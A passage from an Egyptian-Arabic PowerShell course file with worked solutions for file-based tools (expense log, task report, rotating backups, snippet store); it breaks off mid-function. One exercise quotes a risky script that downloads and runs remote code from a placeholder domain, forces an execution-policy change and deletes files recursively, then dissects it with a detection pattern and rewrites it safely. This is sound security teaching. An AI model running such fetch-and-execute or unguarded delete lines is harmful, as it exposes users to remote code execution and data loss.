// تكملة تاب ps: الأقسام دي بتتضاف للتاب اللي اتعرّف في js/tabs/ps/01.js (شرح حقول الدرس في أوله)
MORE("ps", [
    {
      t: "مشروع ٢: أداة بتخزّن بيانات",
      l: 3,
      time: R`حوالي ساعة ونص`,
      goal: [
        R`تبني أداة بتخزّن بيانات في ملف JSON وتقراها تاني من غير ما تتلف.`,
        R`تعرف الفخين اللي بيوقعوا أي حد: فرد المصفوفة، و [[$PSBoundParameters]] جوه دالة.`,
        R`ترجّع objects مش نصوص، عشان ناتج أداتك يتفلتر ويترتّب زي أي أمر.`,
        R`تكتب اختبارات لأداتك تشتغل لوحدها.`,
      ],
      use: {
        prog: R`تخزين الحالة في ملف، والكتابة الذرّية (ملف مؤقت ثم [[Move-Item]])، وإرجاع بيانات بدل نص — دي نفس القرارات في أي backend، بس من غير قاعدة بيانات.`,
        net: R`أدوات المراقبة بتسجّل حالة وبترجّعها؛ لو رجّعت نص هتحتاج تقطّعه بـ regex، ولو رجّعت objects تقدر تفلترها وتصدّرها CSV على طول.`,
        cs: R`الفرق بين تمثيل البيانات (JSON) وعرضها (الجدول اللي بتشوفه) هو فكرة فصل الـ model عن الـ view، وهنا بتشوفها في ٣٠ سطر.`,
      },
      lab: R`New-Item -ItemType Directory "$HOME\lab\task-tool" -Force
Set-Location "$HOME\lab\task-tool"`,
      projects: [
        { lvl: 'صغير', t: R`فكّك كود موجود`, what: R`تاخد سكربت جاهز من النت مش انت كاتبه، تشرحه سطر سطر، وتدوّر فيه على الخطر: مسح، صلاحيات، شبكة. وتعيد كتابته بشكل أأمن. ده التمرين اللي بيخليك تقرا كود غيرك بثقة.`, done: R`عندك ملف فيه شرح لكل سطر بكلامك، وقايمة بكل سطر خطر وليه، والنسخة الجديدة فيها [[-WhatIf]] لكل حاجة بتمسح أو بتغيّر، ومفيهاش [[Invoke-Expression]] على كلام جاي من برا.`, sol: R`**السكربت اللي جه من برا** (مثال متعمّل على شكل اللي بتلاقيه في المنتديات، والدومين وهمي):

~~~powershell risky.ps1
# clean-old.ps1 — من منتدى: "بينضف الملفات القديمة"
$p = $args[0]
iex (iwr 'https://tools.example.com/settings.ps1' -UseBasicParsing).Content
Set-ExecutionPolicy Unrestricted -Scope LocalMachine -Force
gci $p -Recurse | ? { $_.LastWriteTime -lt (Get-Date).AddDays(-$days) } | rm -Recurse -Force
Write-Host "خلصت"
~~~

**أول خطوة: متشغّلوش.** اقراه الأول، وخلي PowerShell يطلّعلك السطور الخطر:

~~~powershell
Select-String -Path .\risky.ps1 -Pattern 'iex|Invoke-Expression|iwr|Invoke-WebRequest|Set-ExecutionPolicy|\brm\b|Remove-Item|-Force' |
  ForEach-Object { "{0}: {1}" -f $_.LineNumber, $_.Line.Trim() }
~~~

~~~text الناتج (PowerShell 7.7 و 5.1 نفس الناتج)
3: iex (iwr 'https://tools.example.com/settings.ps1' -UseBasicParsing).Content
4: Set-ExecutionPolicy Unrestricted -Scope LocalMachine -Force
5: gci $p -Recurse | ? { $_.LastWriteTime -lt (Get-Date).AddDays(-$days) } | rm -Recurse -Force
~~~

**الشرح سطر سطر وقايمة الخطر** (ده الملف اللي بتكتبه بكلامك):

| السطر | بيعمل إيه | الخطر |
|---|---|---|
| ٢ [[$p = $args[0]]] | أول كلمة بعد اسم السكربت | لو نسيتها [[$p]] بيبقى [[$null]] |
| ٣ [[iex (iwr ...).Content]] | بينزّل نص من النت ويشغّله كود | **أخطر سطر**: أي حد يتحكم في الموقع ده (أو في الشبكة بينك وبينه) بيشغّل اللي هو عايزه على جهازك بصلاحياتك |
| ٤ [[Set-ExecutionPolicy Unrestricted -Scope LocalMachine -Force]] | بيغيّر سياسة التشغيل للجهاز كله من غير ما يسألك | تغيير في النظام ملوش علاقة بتنضيف ملفات، ومحتاج Admin |
| ٥ [[gci $p -Recurse ... rm -Recurse -Force]] | بيمسح كل حاجة أقدم من [[$days]] يوم | [[$days]] **مش متعرّف** في أي حتة، و [[$p]] ممكن يبقى فاضي |
| ٦ [[Write-Host "خلصت"]] | رسالة | مفيش، بس مبيقولكش مسح إيه |

**السطر ٥ أخطر مما يبان.** جرّبنا الاتنين اللي ممكن يحصلوا من غير ما نمسح حاجة:

~~~powershell
$days = $null; (Get-Date).Date.AddDays(-$days) -eq (Get-Date).Date
~~~

~~~text الناتج (PowerShell 7.7 و 5.1)
True
~~~

يعني [[-$days]] بقت صفر، والشرط بقى «أقدم من دلوقتي» = **كل الملفات**. وجرّبنا [[gci $p]] و [[$p]] فاضي في فولدر فيه [[f1.txt]] و [[f2.txt]]:

~~~text الناتج (PowerShell 7.7؛ و 5.1 طلّع نفس الملفين)
args.Count=0
f1.txt
f2.txt
~~~

[[gci]] من غير مسار بيشتغل على **الفولدر الحالي**. فلو شغّلت السكربت من غير ما تكتب مسار وانت واقف في [[$HOME]]، كان هيمسح كل ملفاتك.

**النسخة الأأمن:**

~~~powershell clean-old.ps1
[CmdletBinding(SupportsShouldProcess, ConfirmImpact = 'High')]
param(
    [Parameter(Mandatory)]
    [ValidateScript({ Test-Path -LiteralPath $_ -PathType Container })]
    [string]$Path,

    [ValidateRange(1, 3650)]
    [int]$Days = 30
)
$ErrorActionPreference = 'Stop'

$full = (Resolve-Path -LiteralPath $Path).ProviderPath.TrimEnd('\')
$blocked = @($HOME, $env:SystemRoot, $env:ProgramFiles) | ForEach-Object { $_.TrimEnd('\') }
if ($full -match '^[A-Za-z]:$' -or $blocked -contains $full) {
    throw "رافض أنضّف فولدر حساس: $full"
}

$limit = (Get-Date).AddDays(-$Days)
Get-ChildItem -LiteralPath $full -File -Recurse |
    Where-Object LastWriteTime -lt $limit |
    ForEach-Object {
        if ($PSCmdlet.ShouldProcess($_.FullName, 'Remove old file')) {
            Remove-Item -LiteralPath $_.FullName -Confirm:$false
            $_ | Select-Object FullName, LastWriteTime
        }
    }
~~~

| التغيير | بيمنع إيه |
|---|---|
| [[Mandatory]] و [[ValidateScript]] على [[-Path]] | مسار فاضي أو مش موجود (السكربت بيسأل أو بيرفض بدل ما يشتغل على الفولدر الحالي) |
| [[ValidateRange(1, 3650)]] على [[-Days]] بقيمة افتراضية | [[$days]] الفاضي اللي كان بيمسح كل حاجة |
| قايمة فولدرات ممنوعة | تنضيف [[C:\]] أو [[$HOME]] أو فولدر الويندوز بالغلط |
| [[SupportsShouldProcess]] و [[ConfirmImpact = 'High']] | [[-WhatIf]] بيعرض من غير ما يمسح، والمسح بيسأل قبل كل ملف |
| [[-File]] بدل فولدرات و [[Remove-Item]] من غير [[-Recurse -Force]] | مبيمسحش فولدرات كاملة، ولا ملفات read-only من غير ما تقصد |
| مفيش [[iex]] ولا [[Set-ExecutionPolicy]] | الإعدادات لو محتاجها تبقى ملف بيانات (JSON) بيتقري بـ [[ConvertFrom-Json]]، مش كود بيتشغّل |
| بيرجّع object لكل ملف اتمسح | تعرف مسح إيه بالظبط، وتقدر تحفظ القايمة |

و [[-Confirm:$false]] على [[Remove-Item]] الجوّاني لأن [[ShouldProcess]] سأل خلاص؛ من غيرها [[-Confirm]] بيتورّث فبيسأل مرتين على كل ملف (نفس فخ [[Write-Store]] في الدرس).

**نجرّبها على فولدر معمل:** ملفين قديمين (٤٠ و ٩٠ يوم) وملف جديد:

~~~powershell
New-Item -ItemType Directory .\junk\sub -Force | Out-Null
'a' | Set-Content .\junk\old1.log; 'b' | Set-Content .\junk\sub\old2.log; 'c' | Set-Content .\junk\new.log
(Get-Item .\junk\old1.log).LastWriteTime = (Get-Date).AddDays(-40)
(Get-Item .\junk\sub\old2.log).LastWriteTime = (Get-Date).AddDays(-90)

.\clean-old.ps1 -Path .\junk -WhatIf
(Get-ChildItem .\junk -File -Recurse).Count
.\clean-old.ps1 -Path .\junk -Confirm:$false | ForEach-Object { $_.FullName.Replace((Get-Location).Path, '.') }
(Get-ChildItem .\junk -File -Recurse).Name

# الفولدرات الحساسة: بـ -WhatIf كمان للأمان وانت بتجرّب
try { .\clean-old.ps1 -Path C:\ -WhatIf } catch { $_.Exception.Message }
try { .\clean-old.ps1 -Path $HOME -WhatIf } catch { $_.Exception.Message }
try { .\clean-old.ps1 -Path .\nope -WhatIf } catch { ($_.Exception.Message -split "$__btn")[0] }
try { .\clean-old.ps1 -Path .\junk -Days 0 -WhatIf } catch { ($_.Exception.Message -split "$__btn")[0] }
~~~

~~~text الناتج (PowerShell 7.7 و 5.1 نفس الناتج)
What if: Performing the operation "Remove old file" on target "C:\Users\student\lab\junk\old1.log".
What if: Performing the operation "Remove old file" on target "C:\Users\student\lab\junk\sub\old2.log".
3
.\junk\old1.log
.\junk\sub\old2.log
new.log
رافض أنضّف فولدر حساس: C:
رافض أنضّف فولدر حساس: C:\Users\student
Cannot validate argument on parameter 'Path'. The " Test-Path -LiteralPath $_ -PathType Container " validation script for the argument with value ".\nope" did not return a result of True. Determine why the validation script failed, and then try the command again.
Cannot validate argument on parameter 'Days'. The 0 argument is less than the minimum allowed range of 1. Supply an argument that is greater than or equal to 1 and then try the command again.
~~~

[[-WhatIf]] عرض الملفين القديمين والعدد فضل ٣. المسح الحقيقي شال القديمين بس وساب [[new.log]]. و [[C:\]] و [[$HOME]] اترفضوا قبل أي [[Get-ChildItem]]، والمسار الغلط والـ [[Days 0]] وقفوا عند الـ validation قبل ما سطر واحد في السكربت يشتغل.

**[[TrimEnd('\')]]:** [[Resolve-Path C:\]] بيرجّع [[C:\]] و [[$HOME]] ممكن يرجع من غير شرطة في الآخر، فبنشيلها من الاتنين قبل المقارنة، وإلا [[C:\]] مكانش هيطابق [[^[A-Za-z]:$]].` },
        { lvl: 'صغير', t: R`دفتر مصاريف`, what: R`[[spend.ps1 add 50 food]] و [[spend.ps1 list]] بس، والبيانات في JSON بنفس [[Read-Store]] و [[Write-Store]] (الكتابة الآمنة) ونفس حل فخ المصفوفة. من دروس ١ و ٢.`, done: R`أول [[add]] على ملف مش موجود بيشتغل، وأول [[add]] على ملف فيه عنصر واحد مبيقعش بـ [[op_Addition]]، وبعد ما تقفل النافذة وتفتح [[list]] بيرجّع كل المصاريف objects فيها [[amount]] رقم مش نص.`, sol: R`~~~powershell spend.ps1
[CmdletBinding(SupportsShouldProcess)]
param(
    [Parameter(Position = 0)][ValidateSet('add', 'list')][string]$Action = 'list',
    [Parameter(Position = 1)][decimal]$Amount,
    [Parameter(Position = 2)][string]$Category = 'other',
    [string]$StorePath = "$env:LOCALAPPDATA\spend\spend.json"
)
$ErrorActionPreference = 'Stop'

function Read-Store {
    if (-not (Test-Path $StorePath)) { return @() }
    try {
        $raw = Get-Content $StorePath -Raw -Encoding utf8
        if ([string]::IsNullOrWhiteSpace($raw)) { return @() }
        return @(($raw | ConvertFrom-Json))
    } catch { throw "ملف المصاريف تالف: $StorePath" }
}

function Write-Store {
    param([array]$Items)
    $dir = Split-Path -Parent $StorePath
    if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force -WhatIf:$false -Confirm:$false | Out-Null }
    $tmp = "$StorePath.tmp"
    ConvertTo-Json -InputObject $Items -Depth 5 | Set-Content -Path $tmp -Encoding utf8 -WhatIf:$false -Confirm:$false
    Move-Item -Path $tmp -Destination $StorePath -Force -WhatIf:$false -Confirm:$false
}

switch ($Action) {
    'add' {
        if (-not $PSBoundParameters.ContainsKey('Amount') -or $Amount -le 0) { throw 'محتاج مبلغ أكبر من صفر: .\spend.ps1 add 50 food' }
        $items = Read-Store
        $item = [pscustomobject]@{ amount = $Amount; category = $Category; date = (Get-Date).ToString('yyyy-MM-dd') }
        if (-not $PSCmdlet.ShouldProcess("$Amount $Category", 'add')) { return }
        Write-Store -Items (@($items) + $item)
        $item
    }
    'list' { Read-Store }
}
~~~

**نفس [[Read-Store]] و [[Write-Store]] بتوع الدرس** بالتصليحين اللي بيخلّوهم يشتغلوا في 5.1 كمان ([[@(( ))]] في القراية و [[-InputObject]] في الكتابة)، و [[-Confirm:$false]] جوه [[Write-Store]].

**[[[decimal]$Amount]]:** فلوس، و [[decimal]] بيحسب الكسور العشرية بالظبط: [[0.1 + 0.2 -eq 0.3]] طلعت [[False]] و [[0.1d + 0.2d -eq 0.3d]] (الـ [[d]] = decimal) طلعت [[True]] في النسختين. و [[Position = 1]] و [[Position = 2]] عشان [[add 50 food]] تشتغل من غير أسماء.

**بس خد بالك من حاجة لقيناها وإحنا بنجرّب:** دالة [[param([decimal]$a)]] لما ناديناها بـ [[f 0.1]]:

~~~text الناتج (اتشغّل فعلًا في النسختين)
PowerShell 7.7:  0.1000000000000000055511151231
PowerShell 5.1:  0.1
~~~

في 7 الرقم بيتقري [[double]] الأول وبعدين يتحوّل، فالخطأ الصغير بتاع الـ double بيتنقل للـ decimal (وحتى [[f "0.1"]] بين علامتين طلعت نفس الرقم في 7). و [[ConvertFrom-Json]] في 7 بيرجّع الكسور [[Double]] أصلًا. فـ [[decimal]] هنا كويس للعرض والجمع البسيط، ولو محتاج دقة فلوس بجد خزّن **القروش** رقم صحيح ([[5000]] بدل [[50.00]]).

**[[ContainsKey('Amount')]]** عشان نفرّق بين «مكتبش مبلغ» و «كتب صفر» (تمرين فخ النطاق)، والاتنين مرفوضين هنا بس الرسالة بتقول الشكل الصح.

~~~powershell
Test-Path "$env:LOCALAPPDATA\spend\spend.json"
.\spend.ps1 add 50 food
.\spend.ps1 add 12.5 transport
.\spend.ps1 add 30 food | Out-Null
# نافذة جديدة
pwsh -NoProfile -Command ".\spend.ps1 list"
$l = .\spend.ps1 list
$l | ForEach-Object { $_.amount.GetType().Name }
($l | Measure-Object amount -Sum).Sum
try { .\spend.ps1 add 0 food } catch { $_.Exception.Message }
~~~

~~~text الناتج (PowerShell 7.7)
False
amount category date
------ -------- ----
 50.00 food     2026-12-23
amount category  date
------ --------  ----
 12.50 transport 2026-12-23
amount category  date
------ --------  ----
 50.00 food      2026-12-23
 12.50 transport 2026-12-23
 30.00 food      2026-12-23
Double
Double
Double
92.5
محتاج مبلغ أكبر من صفر: .\spend.ps1 add 50 food
~~~

(شلنا السطور الفاضية بين الجداول عشان الناتج يبقى قصير.)

**أول [[add]] على ملف مش موجود** ([[False]] فوق) اشتغل: [[Read-Store]] رجّع قايمة فاضية و [[Write-Store]] عمل الفولدر. **والتاني على ملف فيه عنصر واحد** مقعش بـ [[op_Addition]] بسبب [[@($items) + $item]]. **والقراية من نافذة جديدة** رجّعت التلاتة، و [[amount]] رقم ([[Double]]) فـ [[Measure-Object -Sum]] جمعهم [[92.5]] من غير أي تحويل.

~~~text الناتج (PowerShell 5.1، نفس الأوامر، الجزء اللي فيه فرق)
amount category  date
------ --------  ----
    50 food      2026-12-23
  12.5 transport 2026-12-23
    30 food      2026-12-23
Int32
Decimal
Int32
92.5
~~~

في 5.1 [[ConvertFrom-Json]] بيرجّع الأرقام الصحيحة [[Int32]] والكسور [[Decimal]]، وفي 7 الكل [[Double]]. في الحالتين رقم مش نص، والمجموع واحد.` },
        { lvl: 'متوسط', t: R`تقرير أسبوعي من ملف المهام`, what: R`سكربت بيقرا [[tasks.json]] ويطلّع جدول: كام خلصت، كام متأخرة، وأطول مهمة مفتوحة. كله [[Group-Object]] و [[Measure-Object]] على الـ objects اللي أداتك بترجّعها. من دروس ٤ و ٦.`, done: R`على store تجريبي فيه ١٠ مهام عارف أرقامها، التقرير بيطلّع نفس الأرقام اللي عدّيتها بإيدك. وعلى store فاضي بيطبع أصفار مش errors. وبيشتغل على [[.\task.ps1 list]] مش على الملف مباشرة.`, sol: R`~~~powershell report.ps1
param(
    [string]$StorePath = "$env:LOCALAPPDATA\task-tool\tasks.json",
    [switch]$ByTag
)
$ErrorActionPreference = 'Stop'
$tasks = @(& "$PSScriptRoot\task.ps1" list -StorePath $StorePath)
$today = (Get-Date).Date

if ($ByTag) {
    $tasks | Group-Object tag | Sort-Object Name | ForEach-Object {
        [pscustomobject]@{
            tag  = $_.Name
            all  = $_.Count
            done = @($_.Group | Where-Object done).Count
        }
    }
    return
}

$open    = @($tasks | Where-Object { -not $_.done })
$overdue = @($open | Where-Object { $_.due -and [datetime]$_.due -lt $today })
$oldest  = $open | Sort-Object { [datetime]$_.created } | Select-Object -First 1
$byDone  = $tasks | Group-Object done -AsHashTable

[pscustomobject]@{
    total      = ($tasks | Measure-Object).Count
    done       = if ($byDone -and $byDone[$true]) { $byDone[$true].Count } else { 0 }
    open       = $open.Count
    overdue    = $overdue.Count
    oldestOpen = if ($oldest) { "#$($oldest.id) $($oldest.text)" } else { '-' }
    days       = if ($oldest) { ($today - ([datetime]$oldest.created).Date).Days } else { 0 }
}
~~~

**بيقرا من [[task.ps1 list]] مش من الملف.** كده لو شكل الملف اتغيّر (زي [[nextId]] في تمرين الـ id)، التقرير ميتأثرش، لأنه بيتعامل مع الـ objects اللي الأداة بترجّعها.

| الرقم | جاي منين |
|---|---|
| [[total]] | [[Measure-Object]] على كل المهام |
| [[done]] | [[Group-Object done -AsHashTable]]، والمفتاح [[$true]] |
| [[open]] و [[overdue]] | [[Where-Object]]، والمتأخرة لازم مفتوحة وليها [[due]] أصغر من النهارده |
| [[oldestOpen]] و [[days]] | أقدم مهمة مفتوحة بـ [[Sort-Object]] على [[[datetime]$_.created]] |
| [[-ByTag]] | [[Group-Object tag]] وعدد الخلصانة في كل مجموعة |

[[[datetime]$_.created]] صراحة لأن [[created]] في 7 تاريخ وفي 5.1 نص (تمرين [[Get-Member]])، والتحويل بيخلي الترتيب صح في الاتنين.

**الـ store التجريبي:** ١٠ مهام بتواريخ محسوبة من النهارده، عشان الأرقام تبقى معروفة مهما شغّلته إمتى:

~~~powershell
$d = { param($n) (Get-Date).Date.AddDays($n) }
$rows = @(
  @(1,'اكتب التقرير','work',  -1, $false, -9),
  @(2,'اشتري لبن','home',     $null, $true, -8),
  @(3,'راجع الـ PR','work',    -3, $false, -6),
  @(4,'ادفع الفاتورة','home', -2, $true, -6),
  @(5,'رتّب الصور','home',     $null, $false, -5),
  @(6,'جهّز العرض','work',     2, $false, -4),
  @(7,'اتصل بالبنك','home',   $null, $true, -3),
  @(8,'حدّث السيرة','study',  $null, $false, -2),
  @(9,'خلّص الكورس','study',  5, $true, -2),
  @(10,'صلّح الدرج','home',    $null, $false, -1)
)   # id، النص، التاج، due بالأيام من النهارده، done، created بالأيام
$tasks = foreach ($r in $rows) {
  [pscustomobject]@{ id=$r[0]; text=$r[1]; tag=$r[2]
    due = if ($null -ne $r[3]) { (& $d $r[3]).ToString('yyyy-MM-dd') } else { $null }
    done=$r[4]; created=(& $d $r[5]).AddHours(10).ToString('o') }
}
$store = "$env:LOCALAPPDATA\task-tool\tasks.json"
New-Item -ItemType Directory (Split-Path $store) -Force | Out-Null
ConvertTo-Json -InputObject @($tasks) -Depth 5 | Set-Content $store -Encoding utf8
~~~

**عدّ بإيدك الأول:** الخلصانة ٢ و ٤ و ٧ و ٩ = ٤، فالمفتوحة ٦. المتأخرة المفتوحة #1 (امبارح) و #3 (من ٣ أيام) = ٢؛ و #4 متأخرة بس خلصانة فمتتحسبش، و #6 ميعادها بعد يومين. أقدم مفتوحة #1 من ٩ أيام. والتاجز: home خمسة (٣ خلصانين)، study اتنين (١)، work تلاتة (٠).

~~~powershell
.\report.ps1 | Format-List
.\report.ps1 -ByTag
.\report.ps1 -StorePath "$env:LOCALAPPDATA\none\tasks.json" | Format-List
'[]' | Set-Content "$env:LOCALAPPDATA\empty.json"
.\report.ps1 -StorePath "$env:LOCALAPPDATA\empty.json" | Format-List
.\report.ps1 -StorePath "$env:LOCALAPPDATA\empty.json" -ByTag
~~~

~~~text الناتج (PowerShell 7.7 و 5.1 نفس الناتج، من غير السطور الفاضية)
total      : 10
done       : 4
open       : 6
overdue    : 2
oldestOpen : #1 اكتب التقرير
days       : 9
tag   all done
---   --- ----
home    5    3
study   2    1
work    3    0
total      : 0
done       : 0
open       : 0
overdue    : 0
oldestOpen : -
days       : 0
total      : 0
done       : 0
open       : 0
overdue    : 0
oldestOpen : -
days       : 0
~~~

**نفس الأرقام اللي عدّيناها.** والـ store اللي مش موجود والـ [[[]]] طلّعوا أصفار من غير ولا error، و [[-ByTag]] على الفاضي مطلّعش ولا سطر.

**الأصفار جت منين؟** [[@(& ... list)]] بيدّي قايمة فاضية، و [[Measure-Object]] على فاضي بيدّي [[Count]] صفر. و [[Group-Object -AsHashTable]] على فاضي بيرجّع [[$null]] مش hashtable، فعشان كده الشرط [[if ($byDone -and $byDone[$true])]] قبل ما نقرا منه. ونفس الفكرة في [[oldestOpen]]: لو مفيش مفتوحة، [[$oldest]] بـ [[$null]] فبنكتب [[-]].

في 5.1 التقرير اشتغل بنفس الأرقام بعد ما [[task.ps1]] اتصلح لـ 5.1 (تمرين خطوة التخزين التالت). بكود الدرس زي ما هو، [[list]] في 5.1 كان هيقرا الملف غلط.` },
        { lvl: 'متوسط', t: R`نسخة احتياطية بتتقلّم لوحدها`, what: R`كل مرة الأداة بتكتب، بتسيب نسخة من الملف القديم باسم فيه التاريخ، وبتمسح اللي أقدم من ٧ نسخ. بتتعلم منها الكتابة الذرّية وتقليم اللوج. من درس ١.`, done: R`١٠ عمليات [[add]] ورا بعض بيسيبوا ٧ نسخ بالظبط (أحدث ٧)، وكل نسخة JSON سليم بيتقري بـ [[ConvertFrom-Json]]، و [[-WhatIf]] مبيعملش نسخة ولا بيمسح نسخة.`, sol: R`التعديل في [[task.ps1]] بس: [[Write-Store]] بتنادي [[Save-Backup]] قبل النقل، و [[Save-Backup]] دالة جديدة.

~~~powershell
function Write-Store {
    param([array]$Tasks)
    $dir = Split-Path -Parent $StorePath
    if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force -WhatIf:$false -Confirm:$false | Out-Null }
    $tmp = "$StorePath.tmp"
    , $Tasks | ConvertTo-Json -Depth 5 | Set-Content -Path $tmp -Encoding utf8 -WhatIf:$false -Confirm:$false
    if (Test-Path $StorePath) { Save-Backup }
    Move-Item -Path $tmp -Destination $StorePath -Force -WhatIf:$false -Confirm:$false
}

function Save-Backup {
    param([int]$Keep = 7)
    $bdir = Join-Path (Split-Path -Parent $StorePath) "backups"
    if (-not (Test-Path $bdir)) { New-Item -ItemType Directory -Path $bdir -WhatIf:$false -Confirm:$false | Out-Null }
    $stamp = (Get-Date).ToString("yyyyMMdd-HHmmss-fff")
    Copy-Item -Path $StorePath -Destination (Join-Path $bdir "tasks-$stamp.json") -WhatIf:$false -Confirm:$false
    Get-ChildItem $bdir -Filter "tasks-*.json" | Sort-Object Name -Descending |
        Select-Object -Skip $Keep | Remove-Item -WhatIf:$false -Confirm:$false
}
~~~

**الترتيب مهم:** الجديد بيتكتب في [[.tmp]] الأول، وبعد ما الكتابة تنجح بس بناخد نسخة من **القديم** وبعدين ننقل. لو الكتابة وقعت، مفيش نسخة اتعملت ولا الأصلي اتلمس.

**الاسم فيه الوقت لحد الملي ثانية** ([[yyyyMMdd-HHmmss-fff]])، فالترتيب الأبجدي هو الترتيب الزمني، و [[Sort-Object Name -Descending]] بيحط الأحدث فوق. و [[-fff]] لأن ١٠ عمليات ورا بعض ممكن يحصلوا في نفس الثانية. [[Select-Object -Skip 7]] بيعدّي أحدث ٧ ويبعت الباقي للمسح.

**[[-WhatIf:$false]] و [[-Confirm:$false]] على كل أمر جوه:** [[Save-Backup]] بتتنادى من [[Write-Store]] بس، و [[Write-Store]] مبتتناداش أصلًا لما [[ShouldProcess]] يرجّع [[False]]. فالقرار اتاخد فوق، وجوه مش عايزين [[-WhatIf]] أو [[-Confirm]] يتورّثوا.

~~~powershell
$b = "$env:LOCALAPPDATA\task-tool\backups"
1..10 | ForEach-Object { .\task.ps1 add "مهمة $_" | Out-Null }
(Get-ChildItem $b).Count
Get-ChildItem $b | Sort-Object Name | ForEach-Object {
  $n = @((Get-Content $_.FullName -Raw -Encoding utf8 | ConvertFrom-Json)).Count
  "{0}  {1} مهام" -f ($_.Name -replace '\d{8}-\d{6}-\d{3}','<وقت>'), $n }

$before = (Get-ChildItem $b | Sort-Object Name).Name -join ','
.\task.ps1 add "تجربة" -WhatIf
$after = (Get-ChildItem $b | Sort-Object Name).Name -join ','
"نفس النسخ؟ " + ($before -eq $after)
(Get-ChildItem $b).Count

.\task.ps1 rm -Id 3 | Out-Null
(Get-ChildItem $b).Count
$newest = Get-ChildItem $b | Sort-Object Name | Select-Object -Last 1
@((Get-Content $newest.FullName -Raw -Encoding utf8 | ConvertFrom-Json)).Count
~~~

~~~text الناتج (PowerShell 7.7)
7
tasks-<وقت>.json  3 مهام
tasks-<وقت>.json  4 مهام
tasks-<وقت>.json  5 مهام
tasks-<وقت>.json  6 مهام
tasks-<وقت>.json  7 مهام
tasks-<وقت>.json  8 مهام
tasks-<وقت>.json  9 مهام
What if: Performing the operation "add" on target "#11 تجربة".
نفس النسخ؟ True
7
7
10
~~~

(الوقت في الأسامي استبدلناه بـ [[<وقت>]] في العرض بس.)

**١٠ عمليات [[add]] سابوا ٧ نسخ بالظبط.** أول [[add]] مكانش فيه ملف قديم فمفيش نسخة، فاتعمل ٩ نسخ واتمسح أقدم اتنين (اللي فيهم مهمة ومهمتين). كل نسخة اتقرت بـ [[ConvertFrom-Json]] من غير error، وعدد المهام فيها بيزيد واحد واحد.

**[[-WhatIf]] مغيّرش أسامي النسخ** ولا عددها. **و [[rm]]** عمل نسخة هو كمان (أحدث نسخة فيها ١٠ مهام، يعني الحالة قبل المسح بالظبط)، واتمسحت أقدم واحدة فالعدد فضل ٧. لو مسحت حاجة بالغلط، أحدث نسخة فيها اللي اتمسح.

في 5.1 نفس الناتج بالظبط بعد تصليحات 5.1 في [[Read-Store]] و [[Write-Store]] (تمرين خطوة التخزين التالت).` },
        { lvl: 'كبير', t: R`مخزن snippets متين`, what: R`[[snip.ps1]] بيحفظ أوامر وأكواد بتنساها: [[add]] (نص وتاجز)، و [[find]] (بكلمة أو تاج)، و [[rm]]، و [[export]] و [[import]] لـ CSV. كتابة آمنة بملف مؤقت، ونسخ احتياطية بتتقلّم، و objects في كل الناتج، و [[-WhatIf]] على كل تغيير، ورسالة واضحة لكل مدخل غلط، و [[-StorePath]] عشان الاختبارات. ومعاه [[test.ps1]] بيغطّي كل أمر وبيشتغل في 7 و 5.1. من كل دروس الوحدة.`, done: R`[[test.ps1]] بيعدّي في [[pwsh]] و [[powershell]] ويخرج بـ ٠. [[import]] لملف فيه سطر بايظ بيرفض الملف كله ومبيكتبش نص بيانات. والـ ids مبتتكررش بعد [[rm]]. و [[find docker | Set-Clipboard]] بيحط الكود نفسه في الـ clipboard.`, ext: R`زوّد [[edit]] بيفتح الـ snippet في المحرر، وإكمال تلقائي للتاجز (مشروع ٣)، وخلي الملف في فولدر متزامن (OneDrive) عشان يبقى معاك على كل أجهزتك.`, sol: R`~~~powershell snip.ps1
[CmdletBinding(SupportsShouldProcess)]
param(
    [Parameter(Position = 0)]
    [ValidateSet('add', 'find', 'rm', 'export', 'import')]
    [string]$Action = 'find',

    [Parameter(Position = 1)]
    [string]$Text,

    [string[]]$Tags,
    [string]$Tag,
    [int]$Id,
    [string]$Path,
    [int]$Keep = 7,
    [string]$StorePath = "$env:LOCALAPPDATA\snip\snips.json"
)
$ErrorActionPreference = 'Stop'

function Read-Store {
    if (-not (Test-Path -LiteralPath $StorePath)) { return [pscustomobject]@{ nextId = 1; items = @() } }
    try {
        $raw = Get-Content -LiteralPath $StorePath -Raw -Encoding utf8
        $data = $raw | ConvertFrom-Json
        if ($null -eq $data.nextId) { throw 'no nextId' }
        $data.items = @($data.items | Where-Object { $_ })
        return $data
    } catch {
        throw "ملف الـ snippets تالف: $StorePath"
    }
}

function Save-Backup {
    $bdir = Join-Path (Split-Path -Parent $StorePath) 'backups'
    if (-not (Test-Path $bdir)) { New-Item -ItemType Directory -Path $bdir -WhatIf:$false -Confirm:$false | Out-Null }
    $name = 'snips-{0}.json' -f (Get-Date).ToString('yyyyMMdd-HHmmss-fff')
    Copy-Item -LiteralPath $StorePath -Destination (Join-Path $bdir $name) -WhatIf:$false -Confirm:$false
    Get-ChildItem $bdir -Filter 'snips-*.json' | Sort-Object Name -Descending |
        Select-Object -Skip $Keep | Remove-Item -WhatIf:$false -Confirm:$false
}

function Write-Store {
    param($Data)
    $dir = Split-Path -Parent $StorePath
    if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force -WhatIf:$false -Confirm:$false | Out-Null }
    $tmp = "$StorePath.tmp"
    $out = [ordered]@{ nextId = $Data.nextId; items = @($Data.items) }
    ConvertTo-Json -InputObject $out -Depth 5 | Set-Content -LiteralPath $tmp -Encoding utf8 -WhatIf:$false -Confirm:$false
    if (Test-Path -LiteralPath $StorePath) { Save-Backup }
    Move-Item -LiteralPath $tmp -Destination $StorePath -Force -WhatIf:$false -Confirm:$false
}

function ConvertTo-Snip {
    param($Item)
    $o = [pscustomobject]@{
        id      = [int]$Item.id
        text    = [string]$Item.text
        tags    = @($Item.tags | Where-Object { $_ })
        created = if ($Item.created -is [datetime]) { $Item.created.ToString('o') } else { [string]$Item.created }
    }
    $o.PSObject.TypeNames.Insert(0, 'Snip')
    $o | Add-Member -MemberType ScriptMethod -Name ToString -Value { $this.text } -Force
    $o
}

function New-SnipItem {
    param([int]$NewId, [string]$T, [string[]]$Tg)
    [pscustomobject]@{
        id      = $NewId
        text    = $T
        tags    = @(@($Tg) | Where-Object { $_ } | ForEach-Object { $_.Trim().ToLower() })
        created = (Get-Date).ToString('o')
    }
}

function Add-Snip {
    if ([string]::IsNullOrWhiteSpace($Text)) { throw 'محتاج نص الـ snippet: .\snip.ps1 add "docker ps -a" -Tags docker' }
    $data = Read-Store
    $item = New-SnipItem -NewId $data.nextId -T $Text -Tg $Tags
